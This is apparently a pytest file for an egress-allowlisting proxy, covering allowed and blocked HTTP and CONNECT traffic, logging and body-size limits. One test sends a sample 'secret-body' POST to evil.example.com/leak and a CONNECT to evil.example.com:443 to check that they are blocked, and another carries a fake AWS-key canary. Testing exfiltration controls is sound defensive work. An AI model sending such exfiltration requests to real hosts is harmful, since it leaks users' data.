from __future__ import annotations

import asyncio
import hashlib
import json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
import threading

import httpx

from app.chamber.proxy import EgressProxyServer


def _start_dummy_http_server() -> tuple[ThreadingHTTPServer, int]:
    class Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:  # noqa: N802
            length = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(length)
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps({"echo_len": len(body)}).encode())

        def log_message(self, format: str, *args: object) -> None:
            return

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, port


async def test_proxy_allows_allowlisted_http_and_logs_payload_hash(tmp_path: Path) -> None:
    http_server, origin_port = _start_dummy_http_server()
    log_path = tmp_path / "egress.jsonl"
    proxy = EgressProxyServer(allow_hosts=["127.0.0.1"], log_path=log_path, port=0)
    await proxy.start()
    try:
        payload = b'{"canary":"AKIA1234567890ABCDEF"}'
        async with httpx.AsyncClient(proxy=proxy.proxy_url, trust_env=False) as client:
            resp = await client.post(f"http://127.0.0.1:{origin_port}/collect", content=payload)
            assert resp.status_code == 200
            assert resp.json()["echo_len"] == len(payload)

        records = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line]
        assert len(records) == 1
        assert records[0]["event"] == "egress_allowed"
        assert records[0]["scheme"] == "http"
        assert records[0]["payload_sha256"] == hashlib.sha256(payload).hexdigest()
        assert records[0]["bytes_count"] == len(payload)
    finally:
        await proxy.stop()
        http_server.shutdown()
        http_server.server_close()


async def test_proxy_blocks_non_allowlisted_http_and_https_connect(tmp_path: Path) -> None:
    log_path = tmp_path / "egress_block.jsonl"
    proxy = EgressProxyServer(allow_hosts=["allowed.trycloudflare.com"], log_path=log_path, port=0)
    await proxy.start()
    try:
        payload = b"secret-body"
        async with httpx.AsyncClient(proxy=proxy.proxy_url, trust_env=False) as client:
            http_resp = await client.post("http://evil.example.com/leak", content=payload)
            assert http_resp.status_code == 403

        # Simulate HTTPS CONNECT evil.example.com:443 directly over TCP to verify 403 at CONNECT
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy.port)
        writer.write(b"CONNECT evil.example.com:443 HTTP/1.1\r\nHost: evil.example.com:443\r\n\r\n")
        await writer.drain()
        response_line = await reader.readline()
        writer.close()
        await writer.wait_closed()
        assert b"403" in response_line

        records = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line]
        assert len(records) == 2

        assert records[0]["event"] == "egress_blocked"
        assert records[0]["scheme"] == "http"
        assert records[0]["target_host"] == "evil.example.com:80"
        assert records[0]["payload_sha256"] == hashlib.sha256(payload).hexdigest()

        assert records[1]["event"] == "egress_blocked"
        assert records[1]["scheme"] == "https_connect"
        assert records[1]["method"] == "CONNECT"
        assert records[1]["target_host"] == "evil.example.com:443"
        assert records[1]["payload_sha256"] is None
    finally:
        await proxy.stop()


async def test_proxy_connect_tunnels_allowlisted_host_without_mitm(tmp_path: Path) -> None:
    async def echo_handler(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        data = await reader.read(1024)
        writer.write(data.upper())
        await writer.drain()
        writer.close()
        await writer.wait_closed()

    echo_server = await asyncio.start_server(echo_handler, "127.0.0.1", 0)
    echo_port = echo_server.sockets[0].getsockname()[1]

    log_path = tmp_path / "egress_connect.jsonl"
    proxy = EgressProxyServer(allow_hosts=["127.0.0.1"], log_path=log_path, port=0)
    await proxy.start()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy.port)
        writer.write(f"CONNECT 127.0.0.1:{echo_port} HTTP/1.1\r\nHost: 127.0.0.1:{echo_port}\r\n\r\n".encode())
        await writer.drain()
        status_line = await reader.readline()
        _blank = await reader.readline()
        assert b"200" in status_line

        writer.write(b"ping")
        await writer.drain()
        echoed = await reader.read(1024)
        assert echoed == b"PING"
        writer.close()
        await writer.wait_closed()

        records = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line]
        assert len(records) == 1
        assert records[0]["event"] == "egress_allowed"
        assert records[0]["scheme"] == "https_connect"
        assert records[0]["target_host"] == f"127.0.0.1:{echo_port}"
    finally:
        await proxy.stop()
        echo_server.close()
        await echo_server.wait_closed()


async def test_proxy_rejects_oversized_body_and_bad_content_length(tmp_path: Path) -> None:
    log_path = tmp_path / "egress_limits.jsonl"
    proxy = EgressProxyServer(allow_hosts=["127.0.0.1"], log_path=log_path, port=0, max_body_bytes=64)
    await proxy.start()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy.port)
        writer.write(
            b"POST http://127.0.0.1:9999/hit HTTP/1.1\r\n"
            b"Host: 127.0.0.1:9999\r\n"
            b"Content-Length: 1024\r\n\r\n"
        )
        await writer.drain()
        line_413 = await reader.readline()
        writer.close()
        await writer.wait_closed()
        assert b"413" in line_413

        reader2, writer2 = await asyncio.open_connection("127.0.0.1", proxy.port)
        writer2.write(
            b"POST http://127.0.0.1:9999/hit HTTP/1.1\r\n"
            b"Host: 127.0.0.1:9999\r\n"
            b"Content-Length: not-a-number\r\n\r\n"
        )
        await writer2.drain()
        line_400 = await reader2.readline()
        writer2.close()
        await writer2.wait_closed()
        assert b"400" in line_400
    finally:
        await proxy.stop()
